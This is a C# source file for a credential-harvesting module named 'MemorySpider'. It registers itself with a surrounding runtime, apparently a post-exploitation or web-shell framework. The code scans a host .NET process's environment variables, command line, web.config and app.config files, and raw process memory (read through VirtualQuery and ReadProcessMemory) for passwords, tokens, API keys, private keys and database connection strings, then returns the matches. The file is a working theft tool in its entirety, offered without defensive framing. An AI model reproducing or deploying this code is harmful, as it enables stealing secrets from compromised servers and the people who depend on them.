using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;

namespace Kx7Qm
{
    /// <summary>.NET in-process credential memory scanner: environment, config files,
    /// command line, loaded assembly hints and readable process memory (ASCII/UTF-8/UTF-16).</summary>
    public sealed class MemorySpiderModule
    {
        private static readonly string[] DefaultKeywords = new string[] {
            "password", "passwd", "pwd", "secret", "token", "accesskey", "access_key",
            "secretkey", "secret_key", "connectionstring", "connectionstrings", "connection string",
            "data source=", "server=", "user id=", "uid=", "initial catalog", "database=",
            "api_key", "apikey", "api-key", "credential", "jdbc:", "bearer ", "authorization",
            "mysql://", "postgres://", "postgresql://", "redis://", "mongodb://", "amqp://",
            "private key", "begin rsa", "begin private", "client_secret", "clientsecret",
            "smtp", "mail.password", "accessid", "access_id"
        };

        private static readonly string[] FilterMarkers = new string[] {
            "issensitivekey", "keywords", "m_memoryspider", "memoryspidermodule",
            "defaultkeywords", "filtermarkers", "key = ", "console_item_line",
            "publickeytoken", "processorarchitecture", "winsxs", "systemcompatible",
            "microsoft.windows.", "win32.manifest", "sxs"
        };

        private const uint MEM_COMMIT = 0x1000;
        private const uint PAGE_GUARD = 0x100;
        private const uint PAGE_NOACCESS = 0x01;

        [StructLayout(LayoutKind.Sequential)]
        private struct MEMORY_BASIC_INFORMATION
        {
            public IntPtr BaseAddress;
            public IntPtr AllocationBase;
            public uint AllocationProtect;
            public IntPtr RegionSize;
            public uint State;
            public uint Protect;
            public uint Type;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualQuery(IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, IntPtr dwLength);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesRead);
        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "memoryspider";
            o["typeName"] = "MemorySpider";
            o["runtime"] = "dotnet";
            o["supported"] = true;
            o["methods"] = new string[] { "scan", "info", "list" };
            o["modes"] = new string[] { "fast", "all", "heap", "deep" };
            o["description"] = ".NET in-process credential scan: environment secrets, web.config/app.config, command line, loaded assemblies and process memory strings";
            return o;
        }

        public object list(IDictionary<string, object> args)
        {
            return info(args);
        }

        public object scan(IDictionary<string, object> args)
        {
            Stopwatch sw = Stopwatch.StartNew();
            string scope = Util.StrArg(args, new string[] { "scope", "mode" }, "all").Trim().ToLowerInvariant();
            bool deep = scope == "heap" || scope == "deep";
            string custom = Util.StrArg(args, new string[] { "keywords", "pattern", "regex" }, "").Trim();
            string[] keywords = BuildKeywords(custom);

            Dictionary<string, object> o = new Dictionary<string, object>();
            List<object> categories = new List<object>();
            List<object> flatStrings = new List<object>();
            List<string> seen = new List<string>();
            int total = 0;
            int scannedBytes = 0;
            int scannedRegions = 0;
            List<string> warnings = new List<string>();

            try
            {
                // 1. Environment variables
                List<object> envItems = new List<object>();
                try
                {
                    IDictionary env = Environment.GetEnvironmentVariables();
                    foreach (DictionaryEntry e in env)
                    {
                        string k = Convert.ToString(e.Key) ?? "";
                        string v = Convert.ToString(e.Value) ?? "";
                        if (k.Length == 0) continue;
                        string lowKey = k.ToLowerInvariant();
                        string lowVal = v.ToLowerInvariant();
                        bool hit = MatchAny(lowKey, keywords) || (lowVal.Length > 0 && MatchAny(lowVal, keywords));
                        if (!hit) continue;
                        if (!seen.Contains("env|" + lowKey)) seen.Add("env|" + lowKey);
                        Dictionary<string, object> it = new Dictionary<string, object>();
                        it["key"] = k;
                        it["value"] = Clip(v, 240);
                        envItems.Add(it);
                        AddFlat(flatStrings, k, Clip(v, 200));
                        total++;
                    }
                }
                catch (Exception ex) { warnings.Add("env: " + ex.Message); }
                AddCategory(categories, "Environment", envItems);

                // 2. Command line
                List<object> cmdItems = new List<object>();
                try
                {
                    string cl = Environment.CommandLine;
                    if (cl.Length > 0 && MatchAny(cl.ToLowerInvariant(), keywords))
                    {
                        Dictionary<string, object> it = new Dictionary<string, object>();
                        it["key"] = "CommandLine";
                        it["value"] = Clip(cl, 300);
                        cmdItems.Add(it);
                        AddFlat(flatStrings, "CommandLine", Clip(cl, 240));
                        total++;
                    }
                }
                catch (Exception) { }
                AddCategory(categories, "CommandLine", cmdItems);

                // 3. Config files (web.config / app.config / *.config in app base dir)
                List<object> cfgItems = new List<object>();
                try
                {
                    string baseDir = AppDomain.CurrentDomain.BaseDirectory;
                    List<string> files = new List<string>();
                    string[] candidates = new string[] { "web.config", "app.config", "Web.config", "App.config" };
                    for (int i = 0; i < candidates.Length; i++)
                    {
                        string p = Path.Combine(baseDir, candidates[i]);
                        if (File.Exists(p)) files.Add(p);
                    }
                    try
                    {
                        string[] allCfg = Directory.GetFiles(baseDir, "*.config");
                        for (int i = 0; i < allCfg.Length && files.Count < 12; i++)
                        {
                            if (!files.Contains(allCfg[i])) files.Add(allCfg[i]);
                        }
                    }
                    catch (Exception) { }
                    for (int f = 0; f < files.Count; f++)
                    {
                        try
                        {
                            string text = File.ReadAllText(files[f]);
                            ExtractConfigItems(text, files[f], keywords, cfgItems, flatStrings, seen, ref total);
                        }
                        catch (Exception ex) { warnings.Add("config " + Path.GetFileName(files[f]) + ": " + ex.Message); }
                    }
                }
                catch (Exception ex) { warnings.Add("config: " + ex.Message); }
                AddCategory(categories, "WebConfig", cfgItems);

                // 4. Loaded assemblies (informational + any paths with config)
                List<object> asmItems = new List<object>();
                try
                {
                    Assembly[] asms = AppDomain.CurrentDomain.GetAssemblies();
                    for (int i = 0; i < asms.Length && i < 64; i++)
                    {
                        try
                        {
                            AssemblyName an = asms[i].GetName();
                            string name = an != null ? an.Name : "";
                            if (name.Length == 0) continue;
                            Dictionary<string, object> it = new Dictionary<string, object>();
                            it["key"] = "assembly";
                            string loc = "";
                            try { loc = asms[i].Location; } catch (Exception) { }
                            it["value"] = an.FullName + (loc.Length > 0 ? " @ " + loc : "");
                            asmItems.Add(it);
                        }
                        catch (Exception) { }
                    }
                }
                catch (Exception) { }
                AddCategory(categories, "Assemblies", asmItems);

                // 5. Process memory strings
                List<object> memItems = new List<object>();
                try
                {
                    int budgetMs = deep ? 12000 : 3500;
                    int maxItems = deep ? 120 : 60;
                    ScanProcessMemory(keywords, budgetMs, maxItems, memItems, flatStrings, seen, warnings, out scannedBytes, out scannedRegions, ref total);
                }
                catch (Exception ex) { warnings.Add("memory: " + ex.Message); }
                AddCategory(categories, "ProcessMemory", memItems);

                o["success"] = true;
                o["module"] = "memoryspider";
                o["runtime"] = "dotnet";
                o["mode"] = deep ? "deep" : "fast";
                o["scope"] = scope;
                o["categories"] = categories;
                o["strings"] = flatStrings;
                o["totalFound"] = total;
                o["scannedBytes"] = scannedBytes;
                o["scannedRegions"] = scannedRegions;
                if (warnings.Count > 0) o["warnings"] = warnings;
                o["scanDurationMs"] = sw.ElapsedMilliseconds;
                o["note"] = ".NET in-process scan: environment / config / command line / loaded assemblies / process memory";
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["module"] = "memoryspider";
                o["error"] = ex.GetType().Name + ": " + ex.Message;
                o["scanDurationMs"] = sw.ElapsedMilliseconds;
                return o;
            }
        }

        private static string[] BuildKeywords(string custom)
        {
            if (custom.Length == 0) return DefaultKeywords;
            List<string> list = new List<string>();
            string[] parts = custom.Split(new char[] { ',', ';', '\n', '\r' });
            for (int i = 0; i < parts.Length; i++)
            {
                string p = parts[i].Trim().ToLowerInvariant();
                if (p.Length > 0 && !list.Contains(p)) list.Add(p);
            }
            if (list.Count == 0) return DefaultKeywords;
            return list.ToArray();
        }

        private static bool IsIdentChar(char c)
        {
            return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9');
        }

        private static bool MatchBoundary(string lowText, string[] keywords)
        {
            if (lowText.Length == 0) return false;
            for (int i = 0; i < keywords.Length; i++)
            {
                string kw = keywords[i];
                if (kw.Length == 0) continue;
                bool endsSep = !IsIdentChar(kw[kw.Length - 1]);
                int idx = lowText.IndexOf(kw, StringComparison.Ordinal);
                while (idx >= 0)
                {
                    bool beforeOk = idx == 0 || !IsIdentChar(lowText[idx - 1]);
                    int after = idx + kw.Length;
                    bool afterOk = endsSep || after >= lowText.Length || !IsIdentChar(lowText[after]);
                    if (beforeOk && afterOk) return true;
                    idx = lowText.IndexOf(kw, idx + 1, StringComparison.Ordinal);
                }
            }
            return false;
        }

        private static bool MatchAny(string lowText, string[] keywords)
        {
            if (lowText.Length == 0) return false;
            for (int i = 0; i < keywords.Length; i++)
            {
                if (lowText.IndexOf(keywords[i], StringComparison.Ordinal) >= 0) return true;
            }
            return false;
        }

        private static string Clip(string s, int max)
        {
            if (s == null) return "";
            if (s.Length <= max) return s;
            return s.Substring(0, max) + "...";
        }

        private static void AddFlat(List<object> flat, string key, string value)
        {
            Dictionary<string, object> it = new Dictionary<string, object>();
            it["key"] = key;
            it["value"] = value;
            flat.Add(it);
        }

        private static void AddCategory(List<object> categories, string name, List<object> items)
        {
            Dictionary<string, object> cat = new Dictionary<string, object>();
            cat["name"] = name;
            cat["items"] = items;
            categories.Add(cat);
        }

        private static void ExtractConfigItems(string text, string path, string[] keywords,
            List<object> cfgItems, List<object> flat, List<string> seen, ref int total)
        {
            string file = Path.GetFileName(path);
            // appSettings / add key="..." value="..."
            MatchCollection adds = Regex.Matches(text,
                "<add\\s+[^>]*?(?:key|name)\\s*=\\s*\"([^\"]+)\"[^>]*?(?:value|connectionString)\\s*=\\s*\"([^\"]+)\"",
                RegexOptions.IgnoreCase);
            for (int i = 0; i < adds.Count; i++)
            {
                string k = adds[i].Groups[1].Value;
                string v = adds[i].Groups[2].Value;
                string lowK = k.ToLowerInvariant();
                string lowV = v.ToLowerInvariant();
                if (!MatchAny(lowK, keywords) && !MatchAny(lowV, keywords)) continue;
                string dedupe = "cfg|" + lowK + "|" + lowV;
                if (seen.Contains(dedupe)) continue;
                seen.Add(dedupe);
                Dictionary<string, object> it = new Dictionary<string, object>();
                it["key"] = file + ":" + k;
                it["value"] = Clip(v, 300);
                cfgItems.Add(it);
                AddFlat(flat, file + ":" + k, Clip(v, 240));
                total++;
            }
            // connectionStrings separate pattern (providers etc may order attrs differently)
            MatchCollection conns = Regex.Matches(text,
                "connectionString\\s*=\\s*\"([^\"]+)\"",
                RegexOptions.IgnoreCase);
            for (int i = 0; i < conns.Count; i++)
            {
                string v = conns[i].Groups[1].Value;
                string lowV = v.ToLowerInvariant();
                if (!MatchAny(lowV, keywords)) continue;
                string dedupe = "cfg|cs|" + lowV;
                if (seen.Contains(dedupe)) continue;
                seen.Add(dedupe);
                Dictionary<string, object> it = new Dictionary<string, object>();
                it["key"] = file + ":connectionString";
                it["value"] = Clip(v, 300);
                cfgItems.Add(it);
                AddFlat(flat, file + ":connectionString", Clip(v, 240));
                total++;
            }
        }

        private static void ScanProcessMemory(string[] keywords, int budgetMs, int maxItems,
            List<object> memItems, List<object> flat, List<string> seen, List<string> warnings,
            out int scannedBytes, out int scannedRegions, ref int total)
        {
            scannedBytes = 0;
            scannedRegions = 0;
            Stopwatch sw = Stopwatch.StartNew();
            IntPtr proc = GetCurrentProcess();
            IntPtr addr = IntPtr.Zero;
            long maxAddr = IntPtr.Size == 8 ? 0x7FFFFFFF0000L : 0x7FFF0000L;
            int mbiSize = Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION));
            while (addr.ToInt64() < maxAddr && memItems.Count < maxItems && sw.ElapsedMilliseconds < budgetMs)
            {
                MEMORY_BASIC_INFORMATION mbi;
                if (VirtualQuery(addr, out mbi, new IntPtr(mbiSize)) == IntPtr.Zero) break;
                long baseAddr = mbi.BaseAddress.ToInt64();
                long regionSize = mbi.RegionSize.ToInt64();
                if (regionSize <= 0) break;
                uint protect = mbi.Protect & 0xFF;
                bool readable = mbi.State == MEM_COMMIT
                    && (mbi.Protect & PAGE_GUARD) == 0
                    && protect != PAGE_NOACCESS
                    && (protect == 0x02 || protect == 0x04 || protect == 0x08 || protect == 0x20 || protect == 0x40 || protect == 0x80);
                bool executable = protect == 0x10 || protect == 0x20 || protect == 0x40 || protect == 0x80;
                // scan private/mapped data (where managed heap, strings, config DOMs live)
                if (readable && !executable && regionSize <= 128L * 1024 * 1024)
                {
                    scannedRegions++;
                    long off = 0;
                    byte[] buf = new byte[1024 * 1024];
                    while (off < regionSize && memItems.Count < maxItems && sw.ElapsedMilliseconds < budgetMs)
                    {
                        int want = (int)Math.Min((long)buf.Length, regionSize - off);
                        byte[] chunk = want == buf.Length ? buf : new byte[want];
                        IntPtr got;
                        bool ok = ReadProcessMemory(proc, new IntPtr(baseAddr + off), chunk, want, out got);
                        int n = ok ? got.ToInt32() : 0;
                        if (n > 0)
                        {
                            scannedBytes += n;
                            ScanBuffer(chunk, n, baseAddr + off, keywords, memItems, flat, seen, ref total);
                        }
                        off += want;
                        if (!ok) break;
                    }
                }
                long next = baseAddr + regionSize;
                if (next <= addr.ToInt64()) break;
                addr = new IntPtr(next);
            }
            if (sw.ElapsedMilliseconds >= budgetMs) warnings.Add("memory scan time budget reached (" + budgetMs + "ms)");
        }

        private static bool LooksLikeNoise(string s)
        {
            if (s == null) return true;
            string t = s.Trim();
            if (t.Length < 8) return true;
            string low = t.ToLowerInvariant();
            for (int i = 0; i < FilterMarkers.Length; i++)
            {
                if (low.IndexOf(FilterMarkers[i], StringComparison.Ordinal) >= 0) return true;
            }
            // reject scanner keyword tables / generic declaration strings
            int kwHits = 0;
            for (int i = 0; i < DefaultKeywords.Length; i++)
            {
                if (DefaultKeywords[i].Length <= 5 && low.IndexOf(DefaultKeywords[i], StringComparison.Ordinal) >= 0) kwHits++;
            }
            if (kwHits >= 4) return true;
            if (low.IndexOf("\"password\"", StringComparison.Ordinal) >= 0
                && low.IndexOf("\"passwd\"", StringComparison.Ordinal) >= 0) return true;
            if (low.IndexOf("password,password", StringComparison.Ordinal) >= 0) return true;
            return false;
        }

        private static bool HasAssignmentShape(string s)
        {
            int eq = s.IndexOf('=');
            int colon = s.IndexOf(':');
            int quote = s.IndexOf('"');
            if (eq >= 0) return true;
            if (colon >= 0) return true;
            if (quote >= 0) return true;
            return false;
        }

        private static void ScanBuffer(byte[] buf, int n, long baseVa, string[] keywords,
            List<object> memItems, List<object> flat, List<string> seen, ref int total)
        {
            // ASCII / UTF-8 strings
            int i = 0;
            while (i < n && memItems.Count < 200)
            {
                while (i < n && !IsAsciiPrintable(buf[i])) i++;
                int start = i;
                while (i < n && IsAsciiPrintable(buf[i]) && i - start < 512) i++;
                int len = i - start;
                if (len >= 8)
                {
                    string s = Encoding.ASCII.GetString(buf, start, len);
                    ConsiderCandidate(s, baseVa + start, "mem-ascii", keywords, memItems, flat, seen, ref total);
                }
            }
            // UTF-16LE strings
            i = 0;
            while (i + 1 < n && memItems.Count < 200)
            {
                while (i + 1 < n && !IsUtf16Printable(buf, i)) i += 2;
                int start = i;
                int chars = 0;
                while (i + 1 < n && IsUtf16Printable(buf, i) && chars < 300)
                {
                    i += 2;
                    chars++;
                }
                if (chars >= 5)
                {
                    string s = Encoding.Unicode.GetString(buf, start, chars * 2);
                    ConsiderCandidate(s, baseVa + start, "mem-utf16", keywords, memItems, flat, seen, ref total);
                }
                if (i == start) i += 2;
            }
        }

        private static bool IsAsciiPrintable(byte b)
        {
            return (b >= 0x20 && b <= 0x7E) || b == 0x09;
        }

        private static bool IsUtf16Printable(byte[] buf, int off)
        {
            byte lo = buf[off];
            byte hi = buf[off + 1];
            if (hi != 0) return false;
            return (lo >= 0x20 && lo <= 0x7E) || lo == 0x09;
        }

        private static void ConsiderCandidate(string s, long va, string source, string[] keywords,
            List<object> memItems, List<object> flat, List<string> seen, ref int total)
        {
            if (memItems.Count >= 200 || LooksLikeNoise(s)) return;
            string low = s.ToLowerInvariant();
            if (!MatchBoundary(low, keywords)) return;
            if (!HasAssignmentShape(s)) return;
            string t = s.Trim();
            if (t.Length > 280) t = t.Substring(0, 280) + "...";
            string dedupe = "mem|" + t.ToLowerInvariant();
            if (seen.Contains(dedupe)) return;
            seen.Add(dedupe);
            int eq = t.IndexOf('=');
            int colon = t.IndexOf(':');
            string key = "mem@0x" + va.ToString("x");
            if (eq > 0 && eq < 80)
            {
                string k = t.Substring(0, eq).Trim();
                if (k.Length > 0 && k.Length < 64) key = k;
            }
            else if (colon > 0 && colon < 80)
            {
                string k = t.Substring(0, colon).Trim();
                if (k.Length > 0 && k.Length < 64) key = k;
            }
            Dictionary<string, object> it = new Dictionary<string, object>();
            it["key"] = key + " [" + source + "]";
            it["value"] = t;
            memItems.Add(it);
            AddFlat(flat, key, Clip(t, 220));
            total++;
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("memoryspider", new MemorySpiderModule());
        }
    }
}
